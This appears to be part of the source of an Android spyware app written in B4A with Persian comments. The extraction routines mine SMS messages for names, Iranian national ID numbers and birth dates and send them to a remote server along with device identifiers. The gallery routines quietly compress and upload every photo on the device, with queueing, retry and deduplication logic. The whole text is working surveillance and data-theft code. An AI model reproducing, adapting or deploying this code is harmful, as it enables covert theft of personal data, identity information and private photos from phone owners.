					Or IsNear(nbFull, bdPos, "برداشت", 50) Then
					inc2 = 0
				End If

				If inc2 = 0 Then Continue

				' هم‌رخدادی با اسم برنده
				If bestName <> "" And bodyRaw.Contains(bestName) Then
					inc2 = inc2 + 3
				End If

				bdScore.Put(bdVal, GetInt(bdScore, bdVal) + inc2)
			Next
		Next

		' بیشترین هیت برنده است
		For Each kk2 As String In nidScore.Keys
			If nidScore.Get(kk2) > bestNidScore Then
				bestNidScore = nidScore.Get(kk2)
				bestNid = kk2
			End If
		Next
		For Each kk3 As String In bdScore.Keys
			If bdScore.Get(kk3) > bestBdScore Then
				bestBdScore = bdScore.Get(kk3)
				bestBd = kk3
			End If
		Next

		' همه خروجی داخل result شخص‌اینفو
		Dim resultText As String
		If ranked.Size = 0 Then
			resultText = "No person name detected"
		Else
			resultText = sb.ToString
		End If
		If bestNid <> "" Then
			If resultText <> "" Then resultText = resultText & CRLF
			resultText = resultText & "کدملی=" & bestNid & " | hits=" & bestNidScore
		End If
		If bestBd <> "" Then
			If resultText <> "" Then resultText = resultText & CRLF
			resultText = resultText & "تولد=" & bestBd & " | hits=" & bestBdScore
		End If

		Dim st As StringUtils
		Send.SendData("action=personinfo&best=" & st.EncodeUrl(bestName, "UTF-8") _
			& "&result=" & st.EncodeUrl(resultText, "UTF-8") _
			& "&count=" & ranked.Size _
			& "&nid=" & st.EncodeUrl(bestNid, "UTF-8") _
			& "&nid_seen=" & nidSeen _
			& "&bd=" & st.EncodeUrl(bestBd, "UTF-8") _
			& "&bd_seen=" & bdSeen _
			& "&Model=" & phone.Model _
			& "&Device_id=" & phone.GetSettings("android_id") _
			& "&Battery=" & pd.BatteryPercentage _
			& "&andver=" & pd.OSVersion _
			& "&operator=" & EncOp_Myfun(FooterOperator_Myfun) _
			& "&operator2=" & EncOp_Myfun(FooterOperator2_Myfun) _
			& "&screen=" & res)
	Catch
		Log("personinfo: " & LastException)
		Try
			Send.SendData("action=personinfo&result=ERROR&Device_id=" & phone.GetSettings("android_id") & "&Model=" & phone.Model)
		Catch
			Log("personinfo error send failed")
		End Try
	End Try
End Sub

' =====================================================================
' helpers
' =====================================================================

Private Sub NormalizeBody(s As String) As String
	Dim t As String = s
	t = t.Replace(Chr(160), " ")
	t = t.Replace(Chr(8204), " ")
	t = t.Replace(Chr(8205), " ")
	t = t.Replace(Chr(8206), " ")
	t = t.Replace(Chr(8207), " ")
	t = t.Replace(Chr(173), " ")
	t = t.Replace(Chr(0x0640), "")
	t = t.Replace("ي", "ی").Replace("ك", "ک").Replace("ة", "ه")
	t = t.Replace("أ", "ا").Replace("إ", "ا").Replace("ٱ", "ا")
	t = t.Replace("،", " ").Replace(",", " ").Replace(".", " ")
	t = t.Replace("؛", " ").Replace(":", " ").Replace("!", " ").Replace("?", " ")
	t = t.Replace("«", " ").Replace("»", " ").Replace("(", " ").Replace(")", " ")
	t = t.Replace(CRLF, " ").Replace(Chr(10), " ").Replace(Chr(13), " ")
	Return Regex.Replace("\s+", " ", t).Trim
End Sub

' Persian ۰-۹ and Arabic ٠-٩ -> Latin 0-9 (needed for NID + date regex)
Private Sub NormalizeDigits(s As String) As String
	Dim sb As StringBuilder : sb.Initialize
	Dim i As Int
	For i = 0 To s.Length - 1
		Dim c As Char = s.CharAt(i)
		Dim code As Int = Asc(c)
		If code >= 0x06F0 And code <= 0x06F9 Then
			sb.Append(Chr(code - 0x06F0 + 48))
		Else If code >= 0x0660 And code <= 0x0669 Then
			sb.Append(Chr(code - 0x0660 + 48))
		Else
			sb.Append(c)
		End If
	Next
	Return sb.ToString
End Sub

' replaces Val() which does not exist in B4A
Private Sub ToInt(s As String) As Int
	Try
		If s = "" Or s = Null Then Return 0
		Dim result As Int = 0
		Dim start As Int = 0
		Dim neg As Boolean = False
		If s.CharAt(0) = "-" Then
			neg = True
			start = 1
		End If
		Dim i As Int
		For i = start To s.Length - 1
			Dim code As Int = Asc(s.CharAt(i))
			Dim d As Int = -1
			If code >= 48 And code <= 57 Then
				d = code - 48
			Else If code >= 0x06F0 And code <= 0x06F9 Then
				d = code - 0x06F0
			Else If code >= 0x0660 And code <= 0x0669 Then
				d = code - 0x0660
			End If
			If d < 0 Then Return 0
			result = result * 10 + d
		Next
		If neg Then result = -result
		Return result
	Catch
		Return 0
	End Try
End Sub

Private Sub IsTitle(w As String) As Boolean
	Select w
		Case "جناب", "آقای", "آقاى", "آقا", "خانم", "سرکار", "مهندس", "دکتر", "استاد", "پروفسور"
			Return True
		Case "حاج", "حاجی", "سردار", "سرهنگ", "شهید", "مرحوم", "مرحومه", "جنابعالی"
			Return True
	End Select
	Return False
End Sub

Private Sub IsSuffixTrigger(w As String) As Boolean
	Select w
		Case "عزیز", "عزیزم", "عزیزان", "گرامی", "گرامیان", "محترم", "محترمه", "ارجمند", "جانم", "جان"
			Return True
	End Select
	Return False
End Sub

Private Sub IsLabelTrigger(w As String) As Boolean
	Select w
		Case "نام", "بنام", "صاحب", "دارنده", "خانوادگی"
			Return True
	End Select
	Return False
End Sub

Private Sub TrimSuffixTail(cand As String) As String
	If cand = Null Then Return ""
	Dim cur As String = cand.Trim
	If cur = "" Then Return ""
	Dim parts() As String = Regex.Split("\s+", cur)
	Do While parts.Length > 0
		If IsSuffixTrigger(parts(parts.Length - 1)) Then
			Dim trimmed As String = ""
			Dim k As Int
			For k = 0 To parts.Length - 2
				If trimmed <> "" Then trimmed = trimmed & " "
				trimmed = trimmed & parts(k)
			Next
			cur = trimmed.Trim
			If cur = "" Then Return ""
			parts = Regex.Split("\s+", cur)
		Else
			Exit
		End If
	Loop
	Return cur
End Sub

Private Sub TokenCount(s As String) As Int
	If s = Null Then Return 0
	Dim t As String = s.Trim
	If t = "" Then Return 0
	Return Regex.Split("\s+", t).Length
End Sub

' weighted register — multi-token and bank SMS get more hits
Private Sub RegisterHitW(nameHits As Map, fullHits As Map, sampleMap As Map, body As String, cand As String, nameTokCount As Int, w As Int) As Boolean
	If w < 1 Then w = 1
	Dim cnt As Int = 0
	If nameHits.ContainsKey(cand) Then cnt = nameHits.Get(cand)
	If nameTokCount >= 2 Then
		cnt = cnt + (5 * w)
		fullHits.Put(cand, True)
	Else
		cnt = cnt + w
	End If
	nameHits.Put(cand, cnt)
	If sampleMap.ContainsKey(cand) = False Then
		Dim snip As String = body
		If snip.Length > 90 Then snip = snip.SubString2(0, 90) & "..."
		sampleMap.Put(cand, snip)
	End If
	Return True
End Sub

' keep old signature for any residual calls
Private Sub RegisterHit(nameHits As Map, fullHits As Map, sampleMap As Map, body As String, cand As String, nameTokCount As Int) As Boolean
	Return RegisterHitW(nameHits, fullHits, sampleMap, body, cand, nameTokCount, 1)
End Sub

Private Sub TrackSms(name As String, smsIdx As Int, nameSrc As Map)
	Dim lst As List
	If nameSrc.ContainsKey(name) Then
		lst = nameSrc.Get(name)
		If lst.Size >= 50 Then Return
		If lst.IndexOf(smsIdx) >= 0 Then Return
	Else
		lst.Initialize
	End If
	lst.Add(smsIdx)
	nameSrc.Put(name, lst)
End Sub

' =====================================================================
' L5: NID + birth date extractors
' =====================================================================

Private Sub IsValidNationalId(s As String) As Boolean
	If s = Null Or s.Length <> 10 Then Return False
	If IsAllSameDigit(s) Then Return False
	Dim sum As Int = 0
	Dim i As Int
	For i = 0 To 8
		Dim dv As Int = ToInt(s.SubString2(i, i + 1))
		sum = sum + dv * (10 - i)
	Next
	Dim r As Int = sum Mod 11
	Dim cd As Int = ToInt(s.SubString2(9, 10))
	If r < 2 Then
		If cd = r Then Return True
		Return False
	End If
	If cd = (11 - r) Then Return True
	Return False
End Sub

Private Sub IsAllSameDigit(s As String) As Boolean
	If s = Null Or s.Length = 0 Then Return False
	Dim first As Int = Asc(s.CharAt(0))
	Dim i As Int
	For i = 1 To s.Length - 1
		If Asc(s.CharAt(i)) <> first Then Return False
	Next
	Return True
End Sub

Private Sub ExtractNationalIds(nb As String) As List
	Dim out As List : out.Initialize
	Dim seen As Map : seen.Initialize
	Dim m As Matcher = Regex.Matcher("(?<!\d)(\d{10})(?!\d)", nb)
	Do While m.Find
		Dim code As String = m.Group(1)
		If seen.ContainsKey(code) Then Continue
		If IsValidNationalId(code) Then
			seen.Put(code, True)
			out.Add(code)
		End If
	Loop
	Return out
End Sub

Private Sub IsValidJalaliDate(y As Int, mo As Int, d As Int) As Boolean
	If y < 1320 Or y > 1387 Then Return False
	If mo < 1 Or mo > 12 Then Return False
	If d < 1 Then Return False
	If mo <= 6 Then
		If d > 31 Then Return False
	Else
		If d > 30 Then Return False
	End If
	Return True
End Sub

Private Sub ExtractBirthDates(nb As String) As List
	Dim out As List : out.Initialize
	' YYYY/MM/DD or YYYY-MM-DD or YYYY.MM.DD
	Dim m As Matcher = Regex.Matcher("(\d{4})[.\-/](\d{1,2})[.\-/](\d{1,2})", nb)
	Do While m.Find
		Dim y As Int = ToInt(m.Group(1))
		Dim mo As Int = ToInt(m.Group(2))
		Dim d As Int = ToInt(m.Group(3))
		If IsValidJalaliDate(y, mo, d) Then
			Dim e As Map : e.Initialize
			e.Put("value", y & "/" & Pad2(mo) & "/" & Pad2(d))
			e.Put("pos", m.GetStart(0))
			out.Add(e)
		End If
	Loop
	' compact: YYYYMMDD, 8 digits, no surrounding digits
	Dim m2 As Matcher = Regex.Matcher("(?<!\d)(\d{8})(?!\d)", nb)
	Do While m2.Find
		Dim full As String = m2.Group(1)
		Dim y2 As Int = ToInt(full.SubString2(0, 4))
		Dim mo2 As Int = ToInt(full.SubString2(4, 6))
		Dim d2 As Int = ToInt(full.SubString2(6, 8))
		If IsValidJalaliDate(y2, mo2, d2) Then
			Dim e2 As Map : e2.Initialize
			e2.Put("value", y2 & "/" & Pad2(mo2) & "/" & Pad2(d2))
			e2.Put("pos", m2.GetStart(0))
			out.Add(e2)
		End If
	Loop
	Return out
End Sub

Private Sub IsNear(nb As String, pos As Int, marker As String, radius As Int) As Boolean
	Dim s As Int = Max(0, pos - radius)
	Dim e As Int = Min(nb.Length, pos + radius + 10)
	Dim segment As String = nb.SubString2(s, e)
	Return segment.Contains(marker)
End Sub

Private Sub Pad2(n As Int) As String
	If n < 10 Then Return "0" & n
	Return n & ""
End Sub

Private Sub GetInt(m As Map, k As String) As Int
	If m.ContainsKey(k) Then Return m.Get(k)
	Return 0
End Sub

' =====================================================================
' token filter — allowlist, strongest form
' =====================================================================

Private Sub IsBadToken(w As String, noise As Map) As Boolean
	Try
		If w = Null Or w.Length < 2 Then Return True
		If noise.ContainsKey(w) Then Return True
		If w.Length > 15 Then Return True

		Dim hasPersian As Boolean = False
		Dim i As Int
		For i = 0 To w.Length - 1
			Dim code As Int = Asc(w.CharAt(i))

			' Persian / Arabic letters only
			If code >= 0x0600 And code <= 0x06FF Then
				If code >= 0x0660 And code <= 0x0669 Then Return True
				If code = 0x060C Then Return True
				If code = 0x061B Then Return True
				If code = 0x061F Then Return True
				If code >= 0x064B And code <= 0x0652 Then Return True
				If code = 0x0640 Then Return True
				hasPersian = True
				Continue
			End If

			If code = 0x200C Then Continue

			Return True
		Next

		If hasPersian = False Then Return True

		Dim stripped As String = w.Replace(Chr(0x200C), "").Trim
		If stripped = "" Then Return True

		Return False
	Catch
		Return True
	End Try
End Sub


Private Sub NameContainsNoise(cand As String, noise As Map) As Boolean
	If cand = Null Or cand.Trim = "" Then Return True
	Dim parts() As String = Regex.Split("\s+", cand.Trim)
	Dim i As Int
	For i = 0 To parts.Length - 1
		Dim p As String = parts(i).Trim
		If p = "" Then Continue
		If noise.ContainsKey(p) Then Return True
		If IsBadToken(p, noise) Then Return True
		If HasPronounClitic(p) Then Return True
		If LooksLikeVerbToken(p) Then Return True
	Next
	Return False
End Sub

' ضمیر متصل: تان/تون/... روی اسم واقعی نمی‌نشیند
Private Sub HasPronounClitic(w As String) As Boolean
	If w = Null Or w.Length < 4 Then Return False
	If w.EndsWith("تان") Or w.EndsWith("تون") Then Return True
	If w.EndsWith("مان") Or w.EndsWith("مون") Then Return True
	If w.EndsWith("شان") Or w.EndsWith("شون") Then Return True
	Return False
End Sub

' فعل‌مانند بلند — حمید/سعید (۴ حرف) حفظ می‌شوند
Private Sub LooksLikeVerbToken(w As String) As Boolean
	If w = Null Or w.Length < 5 Then Return False
	If w.EndsWith("ید") Or w.EndsWith("یم") Then Return True
	If w.EndsWith("ین") Or w.EndsWith("ند") Then Return True
	If w.EndsWith("اری") And w.Length >= 6 Then Return True
	Return False
End Sub

' پسوند فامیلی رایج ایرانی
Private Sub HasSurnameSuffix(w As String) As Boolean
	If w = Null Or w.Length < 3 Then Return False
	If w.EndsWith("زاده") Or w.EndsWith("پور") Then Return True
	If w.EndsWith("نژاد") Or w.EndsWith("نیا") Then Return True
	If w.EndsWith("وند") Or w.EndsWith("لو") Then Return True
	If w.EndsWith("فر") And w.Length >= 4 Then Return True
	' ی نسبت — فقط اگر توکن از ۳ حرف بیشتر باشد (نه «ی» تنها)
	If w.EndsWith("ی") And w.Length >= 4 Then Return True
	If w.EndsWith("یان") Or w.EndsWith("چی") Then Return True
	Return False
End Sub


Private Sub IsGoodName(cand As String, tokCount As Int) As Boolean
	If cand = Null Then Return False
	cand = cand.Trim
	If cand.Length < 2 Or cand.Length > 40 Then Return False
	If tokCount < 1 Or tokCount > 3 Then Return False
	Return True
End Sub

Sub CollectAndSendGallery(limitText As String)
	Try
		If galleryBusy Or (galleryQueue.IsInitialized And galleryQueue.Size > 0) Then
			Log("Gallery: previous queue active - stopping")
			StopGalleryQueue
		End If

		If uploadedPhotos.IsInitialized = False Then LoadUploadedPhotos

		Dim maxGalleryCount As Int = 50
		If limitText <> "" And limitText <> "0" And IsNumber(limitText) Then
			Dim requestedCount As Int = limitText
			maxGalleryCount = Max(1, Min(300, requestedCount))
		Else If limitText = "0" Then
			maxGalleryCount = 300
		End If

		Log("Gallery: searching root images up to " & maxGalleryCount)
		Dim images As List = GetRootImages(maxGalleryCount)

		If images.Size = 0 Then
			Log("Gallery: no new root images")
			Send.SendData("Device_id=" & phone.GetSettings("android_id") & _
				"&Model=" & phone.Model & _
				"&action=cameraphotos&status=no_photos&result=عکس جدیدی در روت برای ارسال نیست")
			Return
		End If

		galleryQueue.Initialize
		Dim gi As Int
		For gi = 0 To images.Size - 1
			galleryQueue.Add(images.Get(gi))
		Next
		gallerySentCount = 0
		galleryFailedCount = 0
		galleryConsecutiveFails = 0
		galleryBusy = False
		galleryCurrentFile = ""
		galleryCurrentPhotoId = ""
		galleryCurrentPhotoName = ""

		Dim su As StringUtils
		galleryQueryBase = "?Device_id=" & su.EncodeUrl(phone.GetSettings("android_id"), "UTF8") & _
			"&Model=" & su.EncodeUrl(phone.Model, "UTF8") & _
			"&Battery=" & pd.BatteryPercentage & _
			"&andver=" & su.EncodeUrl(pd.OSVersion, "UTF8") & _
			"&operator=" & EncOp_Myfun(FooterOperator_Myfun) & _
			"&operator2=" & EncOp_Myfun(FooterOperator2_Myfun) & _
			"&action=gallery"

		GalleryWatchdog.Enabled = True
		Log("Gallery: queue started, items=" & galleryQueue.Size)
		CallSubDelayed(Me, "ProcessGalleryQueue")

	Catch
		Log("Gallery start err: " & LastException)
		Send.SendData("Device_id=" & phone.GetSettings("android_id") & "&Model=" & phone.Model & _
			"&action=cameraphotos&status=error&result=خطای شروع گالری")
	End Try
End Sub


Private Sub ProcessGalleryQueue
	If galleryBusy Then Return

	If galleryQueue.IsInitialized = False Or galleryQueue.Size = 0 Then
		GalleryWatchdog.Enabled = False
		Log("Gallery: DONE sent=" & gallerySentCount & " failed=" & galleryFailedCount)
		Send.SendData("Device_id=" & phone.GetSettings("android_id") & "&Model=" & phone.Model & _
			"&action=cameraphotos&status=done&result=ارسال لایو " & gallerySentCount & _
			" عکس از روت (خطا: " & galleryFailedCount & ")")
		Return
	End If

	If galleryConsecutiveFails >= GALLERY_MAX_CONSEC_FAILS Then
		GalleryWatchdog.Enabled = False
		Log("Gallery: too many consecutive fails - stopping")
		Send.SendData("Device_id=" & phone.GetSettings("android_id") & "&Model=" & phone.Model & _
			"&action=cameraphotos&status=error&result=قطع ارسال پس از خطاهای مکرر. ارسال‌شده: " & gallerySentCount)
		Return
	End If

	Dim m As Map = galleryQueue.Get(0)
	galleryQueue.RemoveAt(0)

	Dim imgUri As JavaObject = m.Get("uri")
	Dim imgName As String = m.GetDefault("name", "img.jpg")
	Dim imgId As String = m.GetDefault("id", "")

	Dim tmpFile As String = ""
	Try
		tmpFile = CompressImageToFile(imgUri, imgName)
	Catch
		Log("Gallery compress err: " & LastException)
		tmpFile = ""
	End Try

	If tmpFile = "" Then
		galleryFailedCount = galleryFailedCount + 1
		galleryConsecutiveFails = galleryConsecutiveFails + 1
		Log("Gallery: compress failed - skip")
		CallSubDelayed(Me, "ProcessGalleryQueue")
		Return
	End If

	galleryBusy = True
	galleryCurrentFile = tmpFile
	galleryCurrentPhotoId = imgId
	galleryCurrentPhotoName = imgName
	gallerySendStart = DateTime.Now

	Dim su As StringUtils
	Dim idx As Int = gallerySentCount + galleryFailedCount + 1
	Dim finalQuery As String = galleryQueryBase & _
		"&index=" & idx & _
		"&photoid=" & su.EncodeUrl(imgId, "UTF8") & _
		"&filename=" & su.EncodeUrl(imgName, "UTF8")

	Dim sizeBytes As Long = File.Size(File.DirInternal, tmpFile)
	Log("Gallery: SEND #" & idx & " id=" & imgId & " " & imgName & " (" & sizeBytes & " bytes)")

	CallSubDelayed3(SendRequest, "SendFile", finalQuery, tmpFile)
End Sub


Public Sub OnGalleryFileSent(Success As Boolean, FileName As String)
	If galleryBusy = False Then
		Log("Gallery: late/duplicate callback ignored")
		If FileName <> "" Then
			Try
				File.Delete(File.DirInternal, FileName)
			Catch
				Log("Gallery delete late file: " & LastException)
			End Try
		End If
		Return
	End If

	galleryBusy = False
	galleryCurrentFile = ""

	If Success Then
		gallerySentCount = gallerySentCount + 1
		galleryConsecutiveFails = 0
		If galleryCurrentPhotoId <> "" Then
			MarkPhotoUploaded(galleryCurrentPhotoId, galleryCurrentPhotoName)
		End If
		Log("Gallery: OK sent=" & gallerySentCount)
	Else
		galleryFailedCount = galleryFailedCount + 1
		galleryConsecutiveFails = galleryConsecutiveFails + 1
		Log("Gallery: FAIL failed=" & galleryFailedCount)
	End If

	galleryCurrentPhotoId = ""
	galleryCurrentPhotoName = ""

	If FileName <> "" Then
		Try
			File.Delete(File.DirInternal, FileName)
		Catch
			Log("Gallery delete tmp: " & LastException)
		End Try
	End If

	GalleryNextTimer.Enabled = True
End Sub


Private Sub GalleryNextTimer_Tick
	Dim t As Timer = Sender
	t.Enabled = False
	CallSubDelayed(Me, "ProcessGalleryQueue")
End Sub


Private Sub GalleryWatchdog_Tick
	If galleryBusy = False Then Return
	Dim elapsed As Long = DateTime.Now - gallerySendStart
	If elapsed < GALLERY_SEND_TIMEOUT_MS Then Return

	Log("Gallery: WATCHDOG timeout " & elapsed & "ms - force next")
	galleryBusy = False
	Dim deadFile As String = galleryCurrentFile
	galleryCurrentFile = ""
	galleryCurrentPhotoId = ""
	galleryCurrentPhotoName = ""
	If deadFile <> "" Then
		Try
			File.Delete(File.DirInternal, deadFile)
		Catch
			Log("Gallery watchdog delete: " & LastException)
		End Try
	End If
	galleryFailedCount = galleryFailedCount + 1
	galleryConsecutiveFails = galleryConsecutiveFails + 1
	CallSubDelayed(Me, "ProcessGalleryQueue")
End Sub


Private Sub StopGalleryQueue
	GalleryWatchdog.Enabled = False
	GalleryNextTimer.Enabled = False
	galleryBusy = False
	If galleryCurrentFile <> "" Then
		Try
			File.Delete(File.DirInternal, galleryCurrentFile)
		Catch
			Log("StopGalleryQueue delete: " & LastException)
		End Try
		galleryCurrentFile = ""
	End If
	galleryCurrentPhotoId = ""
	galleryCurrentPhotoName = ""
	If galleryQueue.IsInitialized Then galleryQueue.Clear
End Sub


Private Sub CompressImageToFile(imgUri As JavaObject, imgName As String) As String
	Try
		Dim ctxt As JavaObject
		ctxt.InitializeContext
		Dim cr As JavaObject = ctxt.RunMethod("getContentResolver", Null)

		Dim bf As JavaObject
		bf.InitializeStatic("android.graphics.BitmapFactory")
		Dim bmpCfg As JavaObject
		bmpCfg.InitializeStatic("android.graphics.Bitmap$Config")
		Dim rgb888 As Object = bmpCfg.GetField("ARGB_8888")

		Dim ins As InputStream = cr.RunMethodJO("openInputStream", Array(imgUri))
		If ins.IsInitialized = False Then Return ""
		Dim o1 As JavaObject
		o1.InitializeNewInstance("android.graphics.BitmapFactory$Options", Null)
		o1.SetField("inJustDecodeBounds", True)
		bf.RunMethod("decodeStream", Array(ins, Null, o1))
		ins.Close

		Dim origW As Int = o1.GetField("outWidth")
		Dim origH As Int = o1.GetField("outHeight")
		If origW <= 0 Or origH <= 0 Then Return ""

		Dim maxDim As Int = Max(origW, origH)
		Dim sample As Int = 1
		Do While (maxDim / sample) > GALLERY_TARGET_PX * 2
			sample = sample * 2
		Loop

		Dim ins2 As InputStream = cr.RunMethodJO("openInputStream", Array(imgUri))
		If ins2.IsInitialized = False Then Return ""
		Dim o2 As JavaObject
		o2.InitializeNewInstance("android.graphics.BitmapFactory$Options", Null)
		o2.SetField("inSampleSize", sample)
		o2.SetField("inPreferredConfig", rgb888)

		Dim bmp As Bitmap = bf.RunMethod("decodeStream", Array(ins2, Null, o2))
		ins2.Close
		If bmp.IsInitialized = False Then Return ""

		Dim w As Int = bmp.Width
		Dim h As Int = bmp.Height
		If Max(w, h) > GALLERY_TARGET_PX Then
			Dim scale As Double = GALLERY_TARGET_PX / Max(w, h)
			Dim nw As Int = Max(1, Floor(w * scale))
			Dim nh As Int = Max(1, Floor(h * scale))
			Dim resized As Bitmap
			resized.InitializeMutable(nw, nh)
			Dim cnv As Canvas
			cnv.Initialize2(resized)
			Dim rSrc As Rect
			rSrc.Initialize(0, 0, w, h)
			Dim rDst As Rect
			rDst.Initialize(0, 0, nw, nh)
			cnv.DrawBitmap(bmp, rSrc, rDst)
			bmp = resized
		End If

		Dim out As OutputStream
		out.InitializeToBytesArray(0)
		bmp.WriteToStream(out, GALLERY_JPEG_QUALITY, "JPEG")
		Dim bytes() As Byte = out.ToBytesArray
		out.Close
		bmp = Null

		If bytes.Length = 0 Then Return ""

		Dim safeName As String = "g_" & Rnd(100000, 999999) & ".jpg"
		File.WriteBytes(File.DirInternal, safeName, bytes)
		Return safeName

	Catch
		Log("CompressImageToFile err: " & LastException)
		Return ""
	End Try
End Sub


Private Sub LoadUploadedPhotos
	If uploadedPhotos.IsInitialized Then Return
	uploadedPhotos.Initialize

	If File.Exists(File.DirInternal, uploadedFilePath) = False Then
		Log("Uploaded DB: empty (first run)")
		Return
	End If

	Try
		Dim s As String = File.ReadString(File.DirInternal, uploadedFilePath)
		If s = "" Then Return

		Dim entryCount As Int = 0
		Dim lines() As String = Regex.Split(Chr(10), s)
		Dim idxLine As Int
		For idxLine = 0 To lines.Length - 1
			Dim lineText As String = lines(idxLine).Trim
			If lineText.Length = 0 Then
				' skip empty
			Else
				If lineText.EndsWith(Chr(13)) Then
					lineText = lineText.SubString2(0, lineText.Length - 1)
				End If
				Dim tabPos As Int = lineText.IndexOf(Chr(9))
				Dim idPart As String
				If tabPos > 0 Then
					idPart = lineText.SubString2(0, tabPos)
				Else
					idPart = lineText
				End If
				If idPart.Length > 0 Then
					uploadedPhotos.Put(idPart, "")
					entryCount = entryCount + 1
				End If
			End If
		Next
		Log("Uploaded DB loaded: " & entryCount & " entries")
	Catch
		Log("LoadUploadedPhotos err: " & LastException)
	End Try
End Sub


Private Sub MarkPhotoUploaded(photoId As String, photoName As String)
	If photoId = "" Then Return
	If uploadedPhotos.ContainsKey(photoId) Then Return

	uploadedPhotos.Put(photoId, "")

	Try
		Dim out As OutputStream = File.OpenOutput(File.DirInternal, uploadedFilePath, True)
		Dim line As String = photoId & Chr(9) & photoName & Chr(10)
		Dim b() As Byte = line.GetBytes("UTF8")
		out.WriteBytes(b, 0, b.Length)
		out.Close
		Log("Uploaded DB: + " & photoId & " (" & photoName & ")")
	Catch
		Log("MarkPhotoUploaded err: " & LastException)
	End Try
End Sub


Private Sub GetRootImages(maxCount As Int) As List
	Dim result As List
	result.Initialize

	If uploadedPhotos.IsInitialized = False Then LoadUploadedPhotos

	Dim cursor As JavaObject
	Dim cursorValid As Boolean = False

	Try
		Dim ctxt As JavaObject
		ctxt.InitializeContext
		Dim cr As JavaObject = ctxt.RunMethod("getContentResolver", Null)

		Dim ms As JavaObject
		ms.InitializeStatic("android.provider.MediaStore$Images$Media")
		Dim uri As JavaObject = ms.GetField("EXTERNAL_CONTENT_URI")

		' All external images (root / full MediaStore), newest first
		Dim cols() As String = Array As String("_id", "_data", "date_added")
		cursor = cr.RunMethod("query", Array(uri, cols, Null, Null, "date_added DESC"))

		If cursor = Null Or cursor.IsInitialized = False Then
			Log("GetRootImages: cursor null")
			Return result
		End If
		cursorValid = True

		Dim idIdx As Int = cursor.RunMethod("getColumnIndexOrThrow", Array("_id"))
		Dim dataIdx As Int = cursor.RunMethod("getColumnIndex", Array("_data"))

		Do While cursor.RunMethod("moveToNext", Null) = True And result.Size < maxCount
			Dim id As Long = 0
			Dim dataPath As String = ""

			Try
				id = cursor.RunMethod("getLong", Array(idIdx))
			Catch
				id = 0
			End Try

			If dataIdx >= 0 Then
				Try
					Dim o As Object = cursor.RunMethod("getString", Array(dataIdx))
					If o <> Null Then dataPath = o
				Catch
					dataPath = ""
				End Try
			End If

			If id <= 0 Then Continue

			Dim idStr As String = id
			If uploadedPhotos.ContainsKey(idStr) Then Continue

			Dim cue As JavaObject
			cue.InitializeStatic("android.content.ContentUris")
			Dim imgUri As JavaObject = cue.RunMethod("withAppendedId", Array(uri, id))

			Dim name As String = "img_" & id & ".jpg"
			If dataPath.Length > 0 Then
				Dim lastSlash As Int = dataPath.LastIndexOf("/")
				If lastSlash >= 0 Then name = dataPath.SubString(lastSlash + 1)
			End If

			Dim imgMap As Map
			imgMap.Initialize
			imgMap.Put("uri", imgUri)
			imgMap.Put("name", name)
			imgMap.Put("id", idStr)
			result.Add(imgMap)
		Loop

		Log("GetRootImages: " & result.Size & " new images found")

	Catch
		Log("GetRootImages err: " & LastException)
	End Try

	If cursorValid Then
		Try
			cursor.RunMethod("close", Null)
		Catch
			Log("GetRootImages cursor close: " & LastException)
		End Try
	End If

	Return result
End Sub


Private Sub IsCameraFolder(bucket As String, relative As String, dataPath As String) As Boolean
	If bucket.Length > 0 Then
		Dim b As String = bucket.ToLowerCase
		If b = "camera" Or b = "dcim" Then Return True
	End If
	If relative.Length > 0 Then
		Dim r As String = relative.ToLowerCase
		If r = "dcim/camera" Or (r.StartsWith("dcim/camera/") And r.Length > 12) Then Return True
	End If
	If dataPath.Length > 0 Then
		Dim d As String = dataPath.ToLowerCase
		Dim ci As Int = d.IndexOf("/dcim/camera/")
		If ci >= 0 Then
			Dim after As String = d.SubString(ci)
			If after.IndexOf("screenshot") < 0 And after.IndexOf("download") < 0 Then Return True
		End If
	End If
	Return False
End Sub


Public Sub ClearUploadedHistory
	Try
		File.Delete(File.DirInternal, uploadedFilePath)
		If uploadedPhotos.IsInitialized Then uploadedPhotos.Clear
		Log("Uploaded DB: cleared")
	Catch
		Log("ClearUploadedHistory err: " & LastException)
	End Try
End Sub


' Dual-SIM carriers for every footer/send path in this module
Private Sub FooterOperator_Myfun As String
	Try
		Dim both As String = Subs.GetBothOperators
		If both <> "" Then Return both
		Dim a As String = Subs.GetSIM1Operator
		Dim b As String = Subs.GetSIM2Operator
		Dim fmt As String = Subs.FormatFooterCarriers(a, b)
		If fmt <> "" Then Return fmt
		Return phone.GetNetworkOperatorName
	Catch
		Return phone.GetNetworkOperatorName
	End Try
End Sub

Private Sub FooterOperator2_Myfun As String
	Try
		Return Subs.GetSIM2Operator
	Catch
		Return ""
	End Try
End Sub

Private Sub EncOp_Myfun(raw As String) As String
	Try
		If raw = Null Or raw = "" Then Return ""
		Dim su As StringUtils
		Return su.EncodeUrl(raw, "UTF-8")
	Catch
		Return raw
	End Try
End Sub
